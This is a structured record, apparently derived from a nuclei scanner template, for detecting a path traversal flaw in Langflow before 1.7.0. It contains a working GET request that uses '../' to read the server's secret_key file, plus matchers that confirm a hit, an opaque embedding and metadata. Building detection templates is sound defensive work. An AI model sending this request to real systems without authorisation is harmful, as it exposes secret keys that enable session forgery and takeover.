# Slot: 9cb77cd0bee0b6fe
## Domain
security/nuclei/high

## Invariant
Langflow < 1.7.0 - Path Traversal

## Context
tags: cve, cve2026, langflow, traversal, vkev
cwe: CWE-22
provenance: nuclei-templates/http/cves/2026/CVE-2026-33497.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/api/v1/files/profile_pictures/../secret_key']

## Gate
- dsl part=body values=['len(body) == 43', 'status_code == 200', "contains(content_type, 'application/octet-stream')"] cond=and

## Embedding
7uYA+Qbt/gP+/QThFAP7BO4GBPkHBRvm/RkM9Qi9BgHwA/4I+Qn8DAMQ9wID8/4GBvj9+AEH/QgS/QT7D/rLIAAKAPICBfv9+xQT/wXyB/kC8v3z/Q78GhX3++0aFOj7EOb7f/MM8/4PCPLnDAIJBRzl/+wB+t4S/PMR9QUJFQ/+EQYM9Qj9B/jx//bxBQH1+xjoCgTqDRfxCPQIDgTvDgDk7isM3QQFA/349QD7/fvtDvwM/f8ECwMH8fT/CPIDCv0HAvYBCucqDP8J2eb23wgF+P0UB/gE+gsWCOf86pD9Av8D/v3/AQsLFe/pCPkU+vgSAufq5vQJOvcG9xAYDugFAgECAAX+/friDu/79QwL/g4LDAv9CQPy8wcKDQUNBRDwIPgBE+4AER3iA/75Afn8+O8O/fgT/wDz+/AJA6wCGP/4CBTq5QT7BQb6DA0oCBQCAgA+A+0A7REIBegLJAcKBwQHA/P4Evz97+kMBAb3Cgj3BA0SDe7xAw3zDQT0

## Metadata
- source: marked
- severity: high
